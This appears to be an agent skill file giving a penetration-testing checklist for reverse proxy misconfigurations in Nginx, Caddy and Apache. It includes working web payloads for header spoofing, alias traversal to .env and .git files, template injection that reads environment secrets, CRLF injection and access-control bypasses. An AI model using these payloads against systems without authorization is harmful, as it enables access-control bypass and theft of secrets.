---
name: reverse-proxy-misconfigurations
description: "Reverse proxy misconfig testing (Nginx/Caddy/Varnish). Use when a proxy fronts backends — test spoofable IP headers, alias traversal, missing root, and template injection."
metadata:
  user-invocable: "true"
---

# Reverse Proxy Misconfigurations

## Shortcut
Probe the common proxy bugs: spoof `X-Forwarded-For`/`X-Real-IP` to bypass IP ACLs/rate limits; test Nginx off-by-slash alias traversal (`/static../`); check for missing `root` location exposing config; and for Caddy `templates`, inject Go template expressions via a reflected header (`{{readFile}}`).

## Detection
- IP spoof: add `X-Forwarded-For: 127.0.0.1` to a blocked/admin endpoint; access/limit change = trusted header.
- A path that answers 401 or 403: request_as with `{bypass}` right behind it, where guessing is allowed.
- Alias traversal: if `location /assets` + `alias /path/`, `/assets../NAME` is one folder up from the alias. 403 or a listing for `/assets../` and 404 for `/assetsxx/` is the sign.
- Caddy SSTI: send `Referer: {{now}}` and look for a rendered timestamp in the response.
- False positives: a proxy that overwrites the header (`proxy_set_header X-Forwarded-For $remote_addr`) isn't spoofable. Confirm your value actually reached the backend logic.

## Payloads
Spoofable client-IP headers:
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
```
Nginx off-by-slash alias traversal:
```
GET /assets../.env                  # when: location /assets { alias /var/www/assets/; }
GET /assets../.git/HEAD             # only one folder up: nginx resolves a second /../ before it looks
```
Nginx missing-root config read:
```
GET /nginx.conf                     # when root set globally without a / location
```
Caddy template injection (reflected header):
```
Referer: {{now}}
Referer: {{env "HOME"}}
Referer: {{listFiles "/"}}            # files below the site's own root, not the disk's
Referer: {{readFile "/NAME"}}
```

A redirect that repeats the path (`$uri` in nginx):
```
GET /%0d%0aX-T:%201                 # X-T as a header of its own in the answer: crlf-injection
```
Use curl `--path-as-is`: it takes `/../` out otherwise.

## Bypasses
- 40x on a path -> path-normalization bypasses: `/admin/`, `/admin;/`, `/admin/.`, `/%2e/admin`, `/./admin` ([bypass-url-parser](https://github.com/laluka/bypass-url-parser)).
- `..;/` for Nginx-dir vs Tomcat-`/../` desync to reach protected servlets.

## Escalation & Impact
- IP-ACL/rate-limit bypass -> reach admin/internal endpoints. Alias traversal / missing root -> files of one folder. Caddy template -> files of the site / env secrets.
- Proof: one file that should be private (shortened), or the restricted page's content, beside the refused request.
- Do not report: a 200 that is the same page as `/`; an `X-Forwarded-For` that only shows up in the text.

## Tools
- [gixy](https://github.com/dvershinin/gixy) (Nginx config audit, the maintained fork), [Kyubi](https://github.com/shiblisec/Kyubi) (alias traversal), [bypass-url-parser](https://github.com/laluka/bypass-url-parser).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Reverse%20Proxy%20Misconfigurations
- https://blog.detectify.com/industry-insights/common-nginx-misconfigurations-that-leave-your-web-server-ope-to-attack/

## Also: identity headers, hop-by-hop, trimmed bytes, Apache
- Headers that a login proxy sets and must take away from strangers: X-Remote-User, X-WEBAUTH-USER, X-Forwarded-Email, X-Auth-Request-User, X-Consumer-Username; after client certificates X-SSL-Client-Verify: SUCCESS with
  X-SSL-Client-S-DN, X-Forwarded-Client-Cert. Your own name first, then your second account. Test each route, and the backend's own port. Proof: data, compared with the same call without the header.
- Connection: close, X-Forwarded-For (or Cookie, Authorization, a header the proxy adds): a bad proxy then drops it, and the backend takes you for local. Apache up to 2.4.53: CVE-2022-31813.
- nginx refuses /admin, but the backend cuts off a last byte: curl --path-as-is $'https://H/admin\xA0' (Express; also \x09), \x85 (Flask), ; (Spring), /admin.php/index.php (PHP-FPM).
- Apache before 2.4.60: %3F in a path that RewriteRule builds cuts it: /admin.php%3Fx.php gets past <Files>; ^/html/(.*)$ /$1 reaches the root of the disk.
